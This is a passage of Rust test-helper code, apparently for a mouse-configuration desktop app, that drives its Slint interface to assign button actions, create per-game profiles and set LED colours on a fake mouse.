    at_mouse(desk);
    desk.page().invoke_choose_set(1);
    desk.page().invoke_change_hold();
    desk.page().invoke_open(G9);
    desk.settle();
    assign(desk, FORWARD, "Copy");
    desk.page().invoke_close();
}

fn press_key(desk: &Desk, key: Key) {
    let window = slint::ComponentHandle::window(&desk.window);
    window.dispatch_event(WindowEvent::KeyPressed { text: key.into() });
}

fn ctrl_c(desk: &Desk) {
    for (code, down, now) in [(29, true, 0), (46, true, 90), (46, false, 160)] {
        desk.key(code, down, now);
    }
}

fn search(desk: &Desk, text: &str) {
    desk.settle();
    desk.page().set_search(text.into());
    desk.page().invoke_find(text.into());
}

/// Leaves its panel open.
pub fn assign(desk: &Desk, button: i32, action: &str) {
    desk.page().invoke_open(button);
    desk.choose(action);
}

/// A few things, as somebody has them after a while.
fn changed(desk: &Desk) {
    at_mouse(desk);
    assign(desk, FORWARD, "Copy");
    assign(desk, WHEEL, "Drag to scroll");
    desk.page().invoke_close();
}

/// "Factorio" gets its profile.
pub fn played(desk: &Desk) {
    desk.service.host.in_front("steam_app_427520", "Factorio");
    desk.settle();
    new_profile(desk);
    desk.settle();
    desk.page().invoke_add_program(0);
    desk.settle();
}

/// The list for a new one, on the page of the profiles.
pub fn new_profile(desk: &Desk) {
    desk.page().invoke_show_profiles();
    desk.settle();
    desk.page().invoke_new_profile();
}

/// On their page.
fn three_profiles(desk: &Desk) {
    played(desk);
    desk.service.outside(|settings| {
        settings.profiles.push(SharedProfile {
            id: "work".into(),
            name: "Work".into(),
            apps: vec!["blender".into(), "org.kde.kate".into()],
        });
    });
    desk.settle();
    // Away from the words about that.
    desk.page().invoke_show_settings();
    desk.page().invoke_show_profiles();
    desk.settle();
}

fn many_profiles(desk: &Desk) {
    desk.service.outside(|settings| {
        for n in 0..12 {
            settings.profiles.push(SharedProfile {
                id: format!("p{n}").into(),
                name: format!("{} {LONG_GAME}", n + 1),
                apps: vec![format!("{LONG_GAME} {n}"), format!("{LONG} {n}")],
            });
        }
    });
    desk.settle();
}

/// As `ratonera pause` does.
pub fn pause(desk: &Desk) {
    let host = &desk.service.host;
    host.connect(Box::new(|_| {})).pause().unwrap();
    desk.settle();
}

fn long_game(desk: &Desk) {
    new_profile(desk);
    desk.settle();
    desk.page().invoke_add_program(0);
    desk.settle();
    at_mouse(desk);
}

/// Eight lights whose places nobody has written down.
pub fn nobody_knows_where() -> FakeHost {
    let mut mouse = known();
    mouse.mouse.name = "Another Mouse".into();
    let spec = mouse.mouse.spec.as_mut().expect("known");
    spec.id = "not-drawn".into();
    spec.leds.clear();
    with_mouse(mouse)
}

fn colourful(desk: &Desk) {
    lights(desk);
    desk.page().invoke_choose_color(1);
    for (lamp, color) in [(1, 2), (2, 3), (3, 4), (4, 6), (5, 7), (6, 8), (7, 10)] {
        desk.settle();
        desk.page().invoke_choose_lamp(lamp);
        desk.page().invoke_choose_color(color);
    }
}
